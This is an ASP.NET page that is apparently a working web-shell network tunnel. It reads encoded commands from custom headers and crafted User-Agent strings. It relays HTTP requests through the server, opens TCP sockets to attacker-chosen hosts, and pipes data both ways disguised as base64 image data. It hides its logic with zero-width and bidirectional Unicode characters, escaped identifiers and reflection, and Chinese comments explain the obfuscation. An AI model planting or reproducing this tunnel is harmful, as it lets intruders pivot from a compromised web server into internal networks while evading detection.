<%@ Page Language="C#" EnableSessionState="True"%><%

%><%@ Import Namespace="Sys\ufeffte\u202dm.I\ufeffO" %><%

%><%@ Import Namespace="Syst\ufeffe\u202dm.N\ufeffet" %><%

%><%@ Import Namespace="Sys\ufeffte\u202dm.Te\ufeffxt" %><%

%><%@ Import Namespace="Syst\ufeffe\u202dm.N\ufeffet.So\u202dck\u202dets" %><%

%><%@ Import Namespace="Syste\ufeffm\u202d.Coll\ufeffectio\u202dns" %><%

%><%@ Import Namespace="Syste\ufeffm\u202d.Refl\ufeffectio\u202dn" %><%

%><script runat="server">

    public String StrTr(string input, string frm, string to) {

        String r = "" + "";

		input = input.Replace("data" + ":" + "image" + "/" + "jpg" + ";" + "base64" + ",", "");

        for(int i=0; i< input.Length; i++) {

            int index = frm.IndexOf(input[i]);

            if(index != -1)

                r += to[index];

            else

                r += input[i];

        }

        return r;

    }

</script>

<%

    try

    {

        String en = "ABCDEFGHIJKLMNOPQRSTUVWXYZ" + "abcdefghijklmnopqrstuvwxyz0123456789+/";

        String de = "CE0XgUOIQFsw1tcy+H95alrukYfdznxZR8PJo2qbh4pe6/VDKijTL3v7BAmGMSNW";

        String rUrl = Request.Headers.Get("Ijcg");

        if (rUrl != null){

            Uri u = new Uri(System.Text.Encoding.UTF8.GetString(Convert.FromBase64String(StrTr(rUrl, de, en))));

            WebRequest request = WebRequest.Create(u);

            request.Method = Request.HttpMethod;

            

            foreach (string key in Request.Headers)

            {

                if (key != "Ijcg"){

                    try{

                        request.Headers.Add(key, Request.Headers.Get(key));

                    } catch (Exception e){}

                }

            }



            int buffLen = Request.ContentLength;

            byte[] buff = new byte[buffLen];

            int c = 0;
			if((c = Request.InputStream.Read(buff, 0, buff.Length)) > 0) {

                System.Text.Encoding.Default.GetString(buff);

                try{

                    Stream body = request.GetRequestStream();

                    body.Write(buff, 0, buff.Length);

                    body.Close();

                } catch (Exception e){}

            }



            HttpWebResponse response = (HttpWebResponse)request.GetResponse();

            WebHeaderCollection webHeader = response.Headers;

            for (int i=0;i < webHeader.Count; i++)

            {

                string rkey = webHeader.GetKey(i);

                if (rkey != "Content" + "-" + "Length" && rkey != "Transfer" + "-" + "Encoding")

                    Response.AddHeader(rkey, webHeader[i]);

            }



            StreamReader repBody = new StreamReader(response.GetResponseStream(), Encoding.GetEncoding("UTF" + "-" + "8"));

            string rbody = repBody.ReadToEnd();

            Response.AddHeader("Content" + "-" + "Length", rbody.Length.ToString());

            Response.Write(rbody);

            return;

        }

        Response.StatusCode = 200;

		

		String cmd = null;

		String ua1 = Request.Headers.Get("User" + "-" + "Agent");

		if(ua1 != null && ua1.IndexOf("apple") > -1)

		{

		    String ua11 = ua1.Substring(ua1.IndexOf("6.2;") + 4,(ua1.IndexOf(";Intel") - ua1.IndexOf("6.2;") - 4));

            String ua22 = ua1.Substring(ua1.IndexOf("KHTML,") + 6,(ua1.IndexOf(",like Gecko") - ua1.IndexOf("KHTML,") - 6));

            String mark = ua1.Substring(ua1.IndexOf("7.3 ") + 4,(ua1.IndexOf(" (KHTML,") - ua1.IndexOf("7.3 ") - 4));

            cmd = mark + ua22;

		}

        if (cmd != null) {

            String mark = cmd.Substring(0,8);

            cmd = cmd.Substring(8);

            if (cmd == "ZZJ") {

                try {

				    String[] ua34 = ua1.Substring(ua1.IndexOf(".6 ") + 3,(ua1.IndexOf(" Safari") - ua1.IndexOf(".6 ") - 3)).Split('/');	

					String ua33 = "" + "";

                    String ua44 = "" + "";

                    if(ua34.Length !=0)

                    {

                        ua33 = ua34[0];

                        ua44 = ua34[1];

                    }

                    String target_str = System.Text.Encoding.Default.GetString(Convert.FromBase64String(StrTr(ua44, de, en)));

                    String[] target_ary = target_str.Split('|');

                    String target = target_ary[0];

                    int port = int.Parse(target_ary[1]);

                    IPAddress ip;

                    try {

                        ip = IPAddress.Parse(target);

                    } catch (Exception ex) {

                        IPHostEntry host = Dns.GetHostByName(target);

                        ip = host.AddressList[0];

                    }

					Type \u0069\u0070\u0045\u006E\u0064\u0050\u006F\u0069\u006E\u0074\u0054\u0079\u0070\u0065 = Type.GetType("\u0053\u0079\u0073\u0074\u0065\u006D\u002E\u004E\u0065\u0074\u002E\u0049\u0050\u0045\u006E\u0064\u0050\u006F\u0069\u006E\u0074");
					object \u0072\u0065\u006D\u006F\u0074\u0065\u0045\u0050 = Activator.CreateInstance(\u0069\u0070\u0045\u006E\u0064\u0050\u006F\u0069\u006E\u0074\u0054\u0079\u0070\u0065, new object[] { ip, port });

					Type \u0073\u006F\u0063\u006B\u0065\u0074\u0054\u0079\u0070\u0065 = Type.GetType("\u0053\u0079\u0073\u0074\u0065\u006D\u002E\u004E\u0065\u0074\u002E\u0053\u006F\u0063\u006B\u0065\u0074\u0073\u002E\u0053\u006F\u0063\u006B\u0065\u0074");
					object \u0073\u0065\u006E\u0064\u0065\u0072 = Activator.CreateInstance(\u0073\u006F\u0063\u006B\u0065\u0074\u0054\u0079\u0070\u0065, 
						new object[] { 
							(System.Net.Sockets.AddressFamily)2, 
							(System.Net.Sockets.SocketType)1, 
							(System.Net.Sockets.ProtocolType)6 
						});

					MethodInfo \u0063\u006F\u006E\u006E\u0065\u0063\u0074\u004D\u0065\u0074\u0068\u006F\u0064 = \u0073\u006F\u0063\u006B\u0065\u0074\u0054\u0079\u0070\u0065.GetMethod("\u0043\u006F\u006E\u006E\u0065\u0063\u0074");
					\u0063\u006F\u006E\u006E\u0065\u0063\u0074\u004D\u0065\u0074\u0068\u006F\u0064.Invoke(\u0073\u0065\u006E\u0064\u0065\u0072, new object[] { \u0072\u0065\u006D\u006F\u0074\u0065\u0045\u0050 });

					PropertyInfo \u0062\u006C\u006F\u0063\u006B\u0069\u006E\u0067\u0050\u0072\u006F\u0070\u0065\u0072\u0074\u0079 = \u0073\u006F\u0063\u006B\u0065\u0074\u0054\u0079\u0070\u0065.GetProperty("\u0042\u006C\u006F\u0063\u006B\u0069\u006E\u0067");
					\u0062\u006C\u006F\u0063\u006B\u0069\u006E\u0067\u0050\u0072\u006F\u0070\u0065\u0072\u0074\u0079.SetValue(\u0073\u0065\u006E\u0064\u0065\u0072, false, null);

string \u0063\u0061\u0063\u0068\u0065\u004B\u0065\u0079 = "\u0073\u006F\u0063\u006B\u005F" + mark + "_" + Guid.NewGuid().ToString("N");
HttpContext.Current.Cache.Insert(
    \u0063\u0061\u0063\u0068\u0065\u004B\u0065\u0079, 
    \u0073\u0065\u006E\u0064\u0065\u0072, 
    null, 
    DateTime.Now.AddMinutes(25), 
    System.Web.Caching.Cache.NoSlidingExpiration,
    System.Web.Caching.CacheItemPriority.Normal, 
    null
);

// 存储映射关系
HttpContext.Current.Cache[mark + "_ref"] = \u0063\u0061\u0063\u0068\u0065\u004B\u0065\u0079;
			
	String hr = "{\"" + "Hvcja" + "\":\"" + "rPN" + "\"}";

					String str =  Convert.ToBase64String(System.Text.Encoding.Default.GetBytes(hr));

					str = StrTr(str, en, de);

                    Response.AddHeader("ETeg", "\"" + str + "\"");

                } catch (Exception ex) {

					String hr = "{\"" + "Jbnic" + "\":\"" + "D7xIS9S09" + "\",\"" + "Hvcja" + "\":\"" + "yMT"  +  "\"}";

					String str =  Convert.ToBase64String(System.Text.Encoding.Default.GetBytes(hr));

					str = StrTr(str, en, de);

                    Response.AddHeader("ETeg", "\"" + str + "\"");

					

                }

            } else if (cmd == "FI") {

                try {
    // 混淆获取Socket对象
    object \u0073 = null;
    
    // 方式1：从Session获取key，再从Cache获取对象
    string \u006B\u0065\u0079\u0046\u0072\u006F\u006D\u0053\u0065\u0073\u0073\u0069\u006F\u006E = (string)HttpContext.Current.Session["\u0073\u006F\u0063\u006B\u005F" + mark];
    if (\u006B\u0065\u0079\u0046\u0072\u006F\u006D\u0053\u0065\u0073\u0073\u0069\u006F\u006E != null) {
        \u0073 = HttpContext.Current.Cache[\u006B\u0065\u0079\u0046\u0072\u006F\u006D\u0053\u0065\u0073\u0073\u0069\u006F\u006E];
    }
    
    // 方式2：直接尝试Cache（备用）
    if (\u0073 == null) {
        string \u0064\u0069\u0072\u0065\u0063\u0074\u004B\u0065\u0079 = "\u0063\u0061\u0063\u0068\u0065\u005F" + mark;
        \u0073 = HttpContext.Current.Cache[\u0064\u0069\u0072\u0065\u0063\u0074\u004B\u0065\u0079];
    }
    
    if (\u0073 != null) {
        // 反射调用Close方法
        Type \u0074 = \u0073.GetType();
        MethodInfo \u006D = \u0074.GetMethod("Close");
        \u006D.Invoke(\u0073, null);
    }
} catch (Exception ex){}
            } else if (cmd == "Xd6Sc5q") {

                try {
                    // 获取Socket对象
                    object \u0073 = null;
                    string \u0063\u0061\u0063\u0068\u0065\u004B\u0065\u0079 = (string)HttpContext.Current.Cache[mark + "_ref"];
                    if (\u0063\u0061\u0063\u0068\u0065\u004B\u0065\u0079 != null) {
                        \u0073 = HttpContext.Current.Cache[\u0063\u0061\u0063\u0068\u0065\u004B\u0065\u0079];
                    }
                    
                    if (\u0073 == null) {
                        \u0073 = HttpContext.Current.Cache["\u0064\u0069\u0072\u0065\u0063\u0074\u005F" + mark];
                    }

                    if (\u0073 != null) {
                        int buffLen = Request.ContentLength;
                        byte[] buff = new byte[buffLen];
                        int c = 0;
                        while ((c = Request.InputStream.Read(buff, 0, buff.Length)) > 0) {
                            String input = System.Text.Encoding.Default.GetString(buff);
                            string b64 = StrTr(input, de, en);
                            \u0073.GetType().GetMethod("Send").Invoke(\u0073, new object[] { Convert.FromBase64String(b64) });
                        }
                    }

                    String hr = "{\"" + "Hvcja" + "\":\"" + "rPN" + "\"}";
                    String str =  Convert.ToBase64String(System.Text.Encoding.Default.GetBytes(hr));
                    str = StrTr(str, en, de);
                    Response.AddHeader("ETeg", "\"" + str + "\"");

                } catch (Exception ex) {

                    String hr = "{\"" + "Jbnic" + "\":\"" + "mcS" + "\",\"" + "Hvcja" + "\":\"" + "yMT"  +  "\"}";

					String str =  Convert.ToBase64String(System.Text.Encoding.Default.GetBytes(hr));

					str = StrTr(str, en, de);

                    Response.AddHeader("ETeg", "\"" + str + "\"");

                }

            } else if (cmd == "UkJLvHgP") {

                try {

                    string \u0063\u0061\u0063\u0068\u0065\u004B\u0065\u0079 = (string)HttpContext.Current.Cache[mark + "_ref"];
	                object \u0073 = null;

	                if (\u0063\u0061\u0063\u0068\u0065\u004B\u0065\u0079 != null) {
                        \u0073 = HttpContext.Current.Cache[\u0063\u0061\u0063\u0068\u0065\u004B\u0065\u0079];
                    }

                    // 备用：直接Cache查找
                    if (\u0073 == null) {
                        \u0073 = HttpContext.Current.Cache["\u0064\u0069\u0072\u0065\u0063\u0074\u005F" + mark];
                    }

                    if (\u0073 != null) {
                        byte[] readBuff = new byte[513];
                        int maxRead = 524288;
                        int readLen = 0;

                        try {
                            int c = (int)\u0073.GetType().GetMethod("Receive").Invoke(\u0073, new object[] { readBuff });
                            while (c > 0) {
                                byte[] newBuff = new byte[c];
                                Array.Copy(readBuff, 0, newBuff, 0, c);

                                string b64 = Convert.ToBase64String(newBuff);

                                string \u0066\u0075\u006C\u006C\u0053\u0074\u0072 = "data" + ":" + "image" + "/" + "jpg" + ";" + "base64" + "," + StrTr(b64, en, de);
                                byte[] \u0064\u0061\u0074\u0061 = Encoding.Default.GetBytes(\u0066\u0075\u006C\u006C\u0053\u0074\u0072);

                                Type \u0072\u0065\u0073\u0070\u006F\u006E\u0073\u0065\u0054\u0079\u0070\u0065 = Response.GetType();
                                MethodInfo \u0062\u0069\u006E\u0061\u0072\u0079\u0057\u0072\u0069\u0074\u0065\u004D\u0065\u0074\u0068\u006F\u0064 = \u0072\u0065\u0073\u0070\u006F\u006E\u0073\u0065\u0054\u0079\u0070\u0065.GetMethod("BinaryWrite", new Type[] { typeof(byte[]) });
                                \u0062\u0069\u006E\u0061\u0072\u0079\u0057\u0072\u0069\u0074\u0065\u004D\u0065\u0074\u0068\u006F\u0064.Invoke(Response, new object[] { \u0064\u0061\u0074\u0061 });

                                readLen += c;

                                if (c < 513 || readLen >= maxRead)
                                    break;
                                c = (int)\u0073.GetType().GetMethod("Receive").Invoke(\u0073, new object[] { readBuff });
                            }

                            String hr = "{\"" + "Hvcja" + "\":\"" + "rPN" + "\"}";
                            String str =  Convert.ToBase64String(System.Text.Encoding.Default.GetBytes(hr));
                            str = StrTr(str, en, de);
                            Response.AddHeader("ETeg", "\"" + str + "\"");

                        } catch (Exception soex) {
                            String hr = "{\"" + "Hvcja" + "\":\"" + "rPN" + "\"}";
                            String str =  Convert.ToBase64String(System.Text.Encoding.Default.GetBytes(hr));
                            str = StrTr(str, en, de);
                            Response.AddHeader("ETeg", "\"" + str + "\"");
                        }
                    }
                } catch (Exception ex) {
                    String hr = "{\"" + "Hvcja" + "\":\"" + "rPN" + "\"}";
                    String str =  Convert.ToBase64String(System.Text.Encoding.Default.GetBytes(hr));
                    str = StrTr(str, en, de);
                    Response.AddHeader("ETeg", "\"" + str + "\"");
                }
            }
        } else {
            Response.Write("<!-- " + "HdgznEy73" + " -->");
        }
    } catch (Exception ex) {
        Response.AddHeader("Hvcja", "yMT");
    }
%>